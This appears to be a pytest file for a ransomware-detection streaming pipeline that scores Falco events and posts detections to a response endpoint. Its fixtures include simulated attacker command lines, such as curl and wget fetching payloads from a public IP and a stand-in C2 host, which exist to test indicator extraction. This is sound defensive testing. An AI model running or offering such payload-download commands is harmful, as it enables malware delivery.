"""
Tests for ml_pipeline/faust_app/app.py (Tracks 3+4) - no live Kafka broker,
no live ARM endpoint; hand-rolled fakes, same house style
ml_pipeline/tests/test_aggregator_app.py already uses (not a different
testing library's idioms).

Two required acceptance tests (redesign plan doc's own Track 3/Track 4
acceptance tests):

  - test_score_window_produces_one_detection_with_real_score: a burst of
    `falco-events`-shaped `FalcoEvent`s for one fake entity, all inside one
    30s window, produces exactly one `detections` message, with a REAL
    (not placeholder) score from the real v5 model - proven by
    cross-checking against `backend.ml_scoring.score_events()` called
    directly on the equivalent RawEvents, not just type-checking the
    field.

  - test_post_detection_sends_exact_trigger_payload_to_arm_endpoint: a
    hand-constructed `Detection` reliably triggers the HTTP POST with the
    correct payload shape - does NOT call `score_window()`/
    `backend.ml_scoring`/`backend.risk_fusion` at all, per the plan doc's
    own "these two are independently testable" framing.
"""

from __future__ import annotations

import asyncio
from typing import Any, Dict, List, Optional, Tuple

import pytest

from backend import ml_scoring
from backend.risk_fusion import ThreatIntelResult
from ml_pipeline.faust_app import app as faust_app
from ml_pipeline.faust_app.records import Detection, Entity, FalcoEvent, MlScore, ThreatIntel, WindowRange


# ---------------------------------------------------------------------------
# Track 3: score_window()
# ---------------------------------------------------------------------------


def _window_key(host: str, pid: int) -> Tuple[Tuple[str, int], Tuple[float, float]]:
    """The real shape `on_window_close` hands `score_window()` for a
    `.tumbling()`-windowed Table like `entity_windows`: `(real_key,
    window_range)`, NOT a flat `(host, pid)` pair - confirmed live
    (root/ai-rdr-backend#2 follow-on; see `score_window()`'s own
    docstring, "Real bug this fixes"). The window-range values here are
    placeholders - `score_window()` computes its own window bounds from
    the events' timestamps, never from this tuple."""
    return (host, pid), (0.0, 30.0)


def _write_open_event(
    ts: str, *, hostname: str, pid: int, fd_name: str, cmdline: str, rule: str = None
) -> FalcoEvent:
    return FalcoEvent(
        output=f"{ts}: Notice AIRDR ransomware-pattern write ...",
        priority="Critical",
        rule=rule or faust_app.RULE_WRITE_OPEN,
        time=ts,
        hostname=hostname,
        output_fields={
            "proc.exe": "/usr/bin/bash",
            "proc.pid": pid,
            "proc.cmdline": cmdline,
            "proc.pname": "bash",
            "fd.name": fd_name,
        },
    )


@pytest.fixture(autouse=True)
def _no_real_threat_intel_env(monkeypatch: pytest.MonkeyPatch) -> None:
    # Same clean-env convention ml_pipeline/tests/test_worker_threat_intel.py
    # already uses - force NullThreatIntelClient (no network calls, no real
    # credentials needed) regardless of what's set in the ambient shell.
    for key in (
        "VIRUSTOTAL_API_KEY",
        "THREAT_INTEL_OPENSEARCH_HOST",
        "THREAT_INTEL_OPENSEARCH_USER",
        "THREAT_INTEL_OPENSEARCH_PASSWORD",
        "THREAT_INTEL_OPENSEARCH_PORT",
    ):
        monkeypatch.delenv(key, raising=False)
    faust_app._threat_intel_client.cache_clear()
    yield
    faust_app._threat_intel_client.cache_clear()


def test_score_window_produces_one_detection_with_real_score(monkeypatch: pytest.MonkeyPatch) -> None:
    sent: List[Dict[str, Any]] = []
    monkeypatch.setattr(
        faust_app.detections_topic,
        "send_soon",
        lambda **kwargs: sent.append(kwargs),
    )

    host = "airdr-target"
    pid = 7814
    # A burst of events for one entity, all inside one 30s window - varied
    # extensions/paths, same shape test_ml_scoring.py's own "busy" fixtures
    # use to get a real, non-trivial feature vector out of
    # build_feature_windows() (not every feature at 0/null).
    events = [
        _write_open_event(
            "2026-11-18T17:19:00.100000000Z",
            hostname=host, pid=pid, fd_name="/root/a.docx", cmdline="encrypt --a",
        ),
        _write_open_event(
            "2026-11-18T17:19:05.200000000Z",
            hostname=host, pid=pid, fd_name="/root/b.xlsx", cmdline="encrypt --b",
        ),
        _write_open_event(
            "2026-11-18T17:19:10.300000000Z",
            hostname=host, pid=pid, fd_name="/root/c.pdf", cmdline="encrypt --c",
        ),
        _write_open_event(
            "2026-11-18T17:19:15.400000000Z",
            hostname=host, pid=pid, fd_name="/root/x.GNNCRY", cmdline="encrypt --d",
        ),
    ]

    asyncio.run(faust_app.score_window(_window_key(host, pid), events))

    assert len(sent) == 1
    kwargs = sent[0]
    # A Kafka message key must be byte-serializable - confirmed live,
    # the raw (host, pid) tuple this test used to assert crashed
    # send_soon()'s own buffer with
    # "TypeError: a bytes-like object is required, not 'tuple'".
    # score_window() now sends the same string encoding
    # _entity_key_str() uses for group_by()'s repartition key.
    assert kwargs["key"] == f"{host}:{pid}"
    detection = kwargs["value"]
    assert isinstance(detection, Detection)

    # Real (not placeholder) score: cross-checked against score_events()
    # called directly on the SAME events, converted the same way
    # score_window() itself converts them - proves this is the real v5
    # ensemble's own output, not a hardcoded/placeholder value.
    raw_events = [faust_app._falco_event_to_raw_event(e) for e in events]
    expected = ml_scoring.score_events(raw_events)
    assert len(expected) == 1
    assert detection.ml_score.anomaly_score == pytest.approx(expected[0]["anomaly_score"])
    assert detection.ml_score.model_version == ml_scoring.MODEL_VERSION
    assert isinstance(detection.ml_score.anomaly_score, float)

    assert detection.entity.hostname == host
    assert detection.entity.proc_pid == pid
    assert detection.window.start == "2026-11-18T17:19:00.100Z"
    assert detection.window.end == "2026-11-18T17:19:30.100Z"

    # trigger_payload matches backend.risk_fusion._arm_payload()'s own
    # field whitelist - cross-checked against the REAL function, not just
    # this module's own duplicate of it.
    from backend.risk_fusion import _arm_payload, fuse

    fused = fuse(ml_detection=expected[0], threat_intel_result=ThreatIntelResult(matched=False, source="none configured"))
    fused["ml_detection"] = expected[0]
    real_payload = _arm_payload(fused)
    real_payload["source"] = "faust_stream"
    assert detection.trigger_payload == real_payload


def test_score_window_noop_on_empty_events(monkeypatch: pytest.MonkeyPatch) -> None:
    sent: List[Dict[str, Any]] = []
    monkeypatch.setattr(faust_app.detections_topic, "send_soon", lambda **kwargs: sent.append(kwargs))
    asyncio.run(faust_app.score_window(_window_key("airdr-target", 1), []))
    assert sent == []


# ---------------------------------------------------------------------------
# _extract_indicators() / _is_public_ip() - real IOC extraction
# (task "add real IOC extraction so M4 actually gets used", 2026-11-24)
# ---------------------------------------------------------------------------


def test_is_public_ip_excludes_private_loopback_and_link_local() -> None:
    assert faust_app._is_public_ip("10.20.0.63") is False  # this homelab's own LAN
    assert faust_app._is_public_ip("10.0.0.5") is False
    assert faust_app._is_public_ip("172.17.0.2") is False  # docker's own default bridge
    assert faust_app._is_public_ip("127.0.0.1") is False
    assert faust_app._is_public_ip("169.254.1.1") is False
    assert faust_app._is_public_ip("not-an-ip") is False


def test_is_public_ip_accepts_a_real_public_address() -> None:
    assert faust_app._is_public_ip("1.1.1.1") is True


def test_extract_indicators_finds_a_public_ip_in_cmdline() -> None:
    events = [
        _write_open_event(
            "2026-11-24T10:00:00.000000000Z",
            hostname="airdr-target", pid=1, fd_name="/tmp/payload",
            cmdline="curl -o /tmp/x http://45.33.32.156/payload.bin",
        ),
    ]
    assert faust_app._extract_indicators(events) == {"ip": "45.33.32.156"}


def test_extract_indicators_ignores_this_homelabs_own_lan_ip() -> None:
    events = [
        _write_open_event(
            "2026-11-24T10:00:00.000000000Z",
            hostname="airdr-target", pid=1, fd_name="/tmp/x",
            cmdline="curl http://10.20.0.63:5000/api/arm/trigger",
        ),
    ]
    assert faust_app._extract_indicators(events) == {}


def test_extract_indicators_finds_a_sha256_hash() -> None:
    sha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    events = [
        _write_open_event(
            "2026-11-24T10:00:00.000000000Z",
            hostname="airdr-target", pid=1, fd_name="/tmp/x",
            cmdline=f"verify-checksum {sha256}",
        ),
    ]
    assert faust_app._extract_indicators(events) == {"hash": sha256}


def test_extract_indicators_finds_an_md5_hash() -> None:
    md5 = "d41d8cd98f00b204e9800998ecf8427e"
    events = [
        _write_open_event(
            "2026-11-24T10:00:00.000000000Z",
            hostname="airdr-target", pid=1, fd_name="/tmp/x",
            cmdline=f"verify-checksum {md5}",
        ),
    ]
    assert faust_app._extract_indicators(events) == {"hash": md5}


def test_extract_indicators_finds_a_domain_from_a_url() -> None:
    events = [
        _write_open_event(
            "2026-11-24T10:00:00.000000000Z",
            hostname="airdr-target", pid=1, fd_name="/tmp/x",
            cmdline="wget https://evil-c2.example.net/stage2.sh",
        ),
    ]
    assert faust_app._extract_indicators(events) == {"domain": "evil-c2.example.net"}


def test_extract_indicators_priority_ip_over_hash_over_domain() -> None:
    sha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    events = [
        _write_open_event(
            "2026-11-24T10:00:00.000000000Z",
            hostname="airdr-target", pid=1, fd_name="/tmp/x",
            cmdline=f"curl -o {sha256} https://evil-c2.example.net/{sha256} --resolve evil-c2.example.net:443:45.33.32.156",
        ),
    ]
    # ip found first in the resolve argument wins over the hash/domain
    # also present in the same cmdline - matches
    # M4ThreatIntelClient.lookup()'s own documented ip->hash->domain
    # priority.
    assert faust_app._extract_indicators(events) == {"ip": "45.33.32.156"}


def test_extract_indicators_returns_empty_dict_when_nothing_matches() -> None:
    events = [
        _write_open_event(
            "2026-11-24T10:00:00.000000000Z",
            hostname="airdr-target", pid=1, fd_name="/root/a.docx", cmdline="encrypt --a",
        ),
    ]
    assert faust_app._extract_indicators(events) == {}


def test_score_window_passes_extracted_indicators_to_threat_intel_lookup(monkeypatch: pytest.MonkeyPatch) -> None:
    """score_window() itself: confirms the real call site passes
    _extract_indicators()'s own output through to lookup(), not just
    that the extractor function works in isolation."""
    sent: List[Dict[str, Any]] = []
    monkeypatch.setattr(faust_app.detections_topic, "send_soon", lambda **kwargs: sent.append(kwargs))

    received_indicators: List[Dict[str, Any]] = []

    class _RecordingThreatIntelClient:
        def lookup(self, indicators: Dict[str, Any]) -> ThreatIntelResult:
            received_indicators.append(indicators)
            return ThreatIntelResult(matched=False, source="recording-fake")

    # Wrapped in lru_cache (not a plain lambda) so it still has its own
    # .cache_clear() - the autouse _no_real_threat_intel_env fixture above
    # calls that on teardown, and (due to fixture teardown ordering: that
    # fixture's own teardown runs *before* monkeypatch's revert-all,
    # since it depends on monkeypatch) this patch is still active at that
    # point - a plain lambda would raise AttributeError there instead.
    import functools

    monkeypatch.setattr(faust_app, "_threat_intel_client", functools.lru_cache(maxsize=1)(lambda: _RecordingThreatIntelClient()))

    host, pid = "airdr-target", 7814
    events = [
        _write_open_event(
            "2026-11-24T10:00:00.000000000Z",
            hostname=host, pid=pid, fd_name="/tmp/payload",
            cmdline="curl -o /tmp/x http://45.33.32.156/payload.bin",
        ),
    ]
    asyncio.run(faust_app.score_window(_window_key(host, pid), events))

    assert received_indicators == [{"ip": "45.33.32.156"}]
    assert len(sent) == 1


def test_score_window_does_not_block_the_event_loop_during_a_slow_threat_intel_lookup(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Regression test for the real incident, root/ai-rdr-backend#2: M4
    unreachable -> threat_intel_client.lookup() (a plain synchronous
    method, like every real ThreatIntelClient in backend/risk_fusion.py)
    used to run directly on Faust's single event loop inside this
    (previously sync) callback, blocking it for the lookup's own full
    multi-retry timeout - long enough to miss Kafka heartbeats and
    trigger a consumer-group rebalance mid-processing, which silently
    dropped 19 of 20 simultaneously-closed windows with no error anywhere
    (see that issue's own evidence). score_window() is now `async def`
    and runs the lookup via `run_in_executor()` specifically so this
    can't happen again - this test proves that property directly: a
    "heartbeat" coroutine running concurrently must keep ticking WHILE a
    slow (real `time.sleep()`, not `asyncio.sleep()` - matching every
    real ThreatIntelClient's actual blocking-call shape) lookup is still
    in flight. Before this fix, the heartbeat would be fully starved for
    the entire duration of the sleep."""
    monkeypatch.setattr(faust_app.detections_topic, "send_soon", lambda **kwargs: None)

    class _SlowThreatIntelClient:
        def lookup(self, indicators: Dict[str, Any]) -> ThreatIntelResult:
            import time as _time

            _time.sleep(0.3)
            return ThreatIntelResult(matched=False, source="slow-fake")

    import functools

    monkeypatch.setattr(faust_app, "_threat_intel_client", functools.lru_cache(maxsize=1)(lambda: _SlowThreatIntelClient()))

    host, pid = "airdr-target", 7814
    events = [
        _write_open_event(
            "2026-11-24T10:00:00.000000000Z", hostname=host, pid=pid, fd_name="/tmp/payload",
            cmdline="encrypt --a",
        ),
    ]

    # Tick-counting a concurrent heartbeat does NOT actually discriminate
    # here: even fully blocked, the heartbeat eventually runs to
    # completion right after the blocking call finishes, so a tick-count
    # assertion passes either way - confirmed by directly comparing a
    # deliberately-blocking stand-in against the real fix with the same
    # harness this test uses. What DOES discriminate is wall-clock time:
    # concurrent (fixed) -> total time ~= max(lookup, heartbeat); blocked
    # (the bug) -> total time ~= lookup + heartbeat (serialized). Measured
    # directly: ~0.3s fixed vs ~0.6s blocked for these same durations.
    import time as _time

    async def heartbeat() -> None:
        await asyncio.sleep(0.3)

    async def run_both() -> float:
        t0 = _time.monotonic()
        await asyncio.gather(faust_app.score_window(_window_key(host, pid), events), heartbeat())
        return _time.monotonic() - t0

    elapsed = asyncio.run(run_both())

    # Concurrent (fixed) should land near 0.3s; blocked (the bug) would
    # land near 0.6s. 0.45s splits the difference with real margin for
    # scheduling jitter in either direction.
    assert elapsed < 0.45, (
        f"gather(score_window, heartbeat) took {elapsed:.3f}s for two 0.3s-long "
        "operations - they ran sequentially, not concurrently, meaning the "
        "threat-intel lookup blocked the event loop - exactly the bug this "
        "test guards against"
    )


# ---------------------------------------------------------------------------
# RULE_HONEYFILE_ACCESS routing (task "add real IOC extraction so M4
# actually gets used" follow-on, 2026-11-24)
# ---------------------------------------------------------------------------


def test_falco_event_to_raw_event_sets_honey_file_triggered_for_honeyfile_rule() -> None:
    event = _write_open_event(
        "2026-11-24T12:00:00.000000000Z",
        hostname="airdr-target", pid=1, fd_name="/srv/finance/Q3_2026_Payroll_Master.xlsx",
        cmdline="cat /srv/finance/Q3_2026_Payroll_Master.xlsx",
        rule=faust_app.RULE_HONEYFILE_ACCESS,
    )
    raw = faust_app._falco_event_to_raw_event(event)
    assert raw.honey_file_triggered is True
    assert raw.kind == "fs_event"
    assert raw.file_path == "/srv/finance/Q3_2026_Payroll_Master.xlsx"


def test_falco_event_to_raw_event_does_not_set_honey_file_triggered_for_other_rules() -> None:
    event = _write_open_event(
        "2026-11-24T12:00:00.000000000Z",
        hostname="airdr-target", pid=1, fd_name="/root/a.docx", cmdline="encrypt --a",
    )
    raw = faust_app._falco_event_to_raw_event(event)
    assert raw.honey_file_triggered is False


def test_score_window_stamps_honeyfile_triggered_on_trigger_payload(monkeypatch: pytest.MonkeyPatch) -> None:
    sent: List[Dict[str, Any]] = []
    monkeypatch.setattr(faust_app.detections_topic, "send_soon", lambda **kwargs: sent.append(kwargs))

    host, pid = "airdr-target", 7814
    events = [
        _write_open_event(
            "2026-11-24T12:00:00.000000000Z",
            hostname=host, pid=pid, fd_name="/srv/finance/Q3_2026_Payroll_Master.xlsx",
            cmdline="cat /srv/finance/Q3_2026_Payroll_Master.xlsx",
            rule=faust_app.RULE_HONEYFILE_ACCESS,
        ),
    ]
    asyncio.run(faust_app.score_window(_window_key(host, pid), events))

    assert len(sent) == 1
    detection = sent[0]["value"]
    assert isinstance(detection, Detection)
    # This is the field backend/arm.py's select_playbook()/
    # effective_risk_tier() actually check - presence (not just truthiness
    # somewhere in the dashboard-only signal) is the real assertion here.
    assert detection.trigger_payload["honeyfile_triggered"] is True


def test_score_window_omits_honeyfile_triggered_key_when_not_honeyfile(monkeypatch: pytest.MonkeyPatch) -> None:
    """Conditional-presence convention, same as detection_id/indicator/
    ml_detection in _build_trigger_payload() - absent, not False, for a
    normal (non-honeyfile) window."""
    sent: List[Dict[str, Any]] = []
    monkeypatch.setattr(faust_app.detections_topic, "send_soon", lambda **kwargs: sent.append(kwargs))

    host, pid = "airdr-target", 7814
    events = [
        _write_open_event(
            "2026-11-24T12:00:00.000000000Z",
            hostname=host, pid=pid, fd_name="/root/a.docx", cmdline="encrypt --a",
        ),
    ]
    asyncio.run(faust_app.score_window(_window_key(host, pid), events))

    assert len(sent) == 1
    detection = sent[0]["value"]
    assert "honeyfile_triggered" not in detection.trigger_payload


def test_score_window_honeyfile_trigger_payload_routes_to_pb04_in_arm(monkeypatch: pytest.MonkeyPatch) -> None:
    """End-to-end across the module boundary: not just that this app
    stamps the field, but that ARM's REAL, already-existing
    select_playbook() (backend/arm.py - unmodified by this task) actually
    routes the exact payload this produces to PB-04, regardless of
    risk_tier. Closes the loop the other tests in this section only take
    halfway."""
    from backend import arm, playbooks

    sent: List[Dict[str, Any]] = []
    monkeypatch.setattr(faust_app.detections_topic, "send_soon", lambda **kwargs: sent.append(kwargs))

    host, pid = "airdr-target", 7814
    events = [
        _write_open_event(
            "2026-11-24T12:00:00.000000000Z",
            hostname=host, pid=pid, fd_name="/srv/records/Employee_SSN_Records.pdf",
            cmdline="rm /srv/records/Employee_SSN_Records.pdf",
            rule=faust_app.RULE_HONEYFILE_ACCESS,
        ),
    ]
    asyncio.run(faust_app.score_window(_window_key(host, pid), events))

    trigger_payload = sent[0]["value"].trigger_payload
    assert arm.select_playbook(trigger_payload) is playbooks.PB_04
    assert arm.effective_risk_tier(trigger_payload) == "critical"


# ---------------------------------------------------------------------------
# Track 4: post_detection() / trigger_arm bridge - independent of Track 3
# ---------------------------------------------------------------------------


class _FakeResponse:
    def __init__(self, status: int = 200) -> None:
        self.status = status

    async def __aenter__(self) -> "_FakeResponse":
        return self

    async def __aexit__(self, *exc: Any) -> bool:
        return False

    def raise_for_status(self) -> None:
        if self.status >= 400:
            raise RuntimeError(f"HTTP {self.status}")


class _FakeSession:
    """Hand-rolled fake for `aiohttp.ClientSession` - records every
    `.post()` call's (url, json) exactly as made, same "just record the
    call" convention `backend/tests/fakes.py`'s `FakeTriggerSender` already
    uses for `TriggerSender.send()`."""

    def __init__(self, status: int = 200) -> None:
        self.calls: List[Tuple[str, Optional[Dict[str, Any]]]] = []
        self._status = status

    def post(self, url: str, json: Optional[Dict[str, Any]] = None) -> _FakeResponse:
        self.calls.append((url, json))
        return _FakeResponse(self._status)


def _hand_built_detection() -> Detection:
    # Hand-constructed directly - no call into score_window()/ml_scoring/
    # risk_fusion anywhere in this test, per the plan doc's own "these two
    # are independently testable" framing.
    trigger_payload = {
        "host": "airdr-target",
        "entity": "airdr-target:7814",
        "risk_tier": "critical",
        "signals": ["ml_anomaly", "threat_intel"],
        "process_id": 7814,
        "indicator": "deadbeefcafe",
        "source": "faust_stream",
    }
    return Detection(
        entity=Entity(hostname="airdr-target", proc_pid=7814),
        window=WindowRange(start="2026-11-18T17:19:00.000Z", end="2026-11-18T17:19:30.000Z"),
        ml_score=MlScore(anomaly_score=0.87, model_version="v5"),
        threat_intel=ThreatIntel(matched=True, indicator="deadbeefcafe", source="virustotal"),
        risk_tier="critical",
        signals=["ml_anomaly", "threat_intel"],
        trigger_payload=trigger_payload,
    )


def test_post_detection_sends_exact_trigger_payload_to_arm_endpoint() -> None:
    detection = _hand_built_detection()
    session = _FakeSession()
    endpoint = "http://10.20.0.63:5000/api/arm/trigger"

    asyncio.run(faust_app.post_detection(session, detection, endpoint))

    assert session.calls == [(endpoint, detection.trigger_payload)]


def test_post_detection_raises_on_http_error_status() -> None:
    detection = _hand_built_detection()
    session = _FakeSession(status=500)
    endpoint = "http://10.20.0.63:5000/api/arm/trigger"

    with pytest.raises(RuntimeError):
        asyncio.run(faust_app.post_detection(session, detection, endpoint))


def test_arm_trigger_endpoint_matches_worker_convention(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv("ARM_TRIGGER_URL", raising=False)
    assert faust_app.arm_trigger_endpoint() == "http://10.20.0.63:5000/api/arm/trigger"

    monkeypatch.setenv("ARM_TRIGGER_URL", "http://10.20.0.66:9000/")
    assert faust_app.arm_trigger_endpoint() == "http://10.20.0.66:9000/api/arm/trigger"
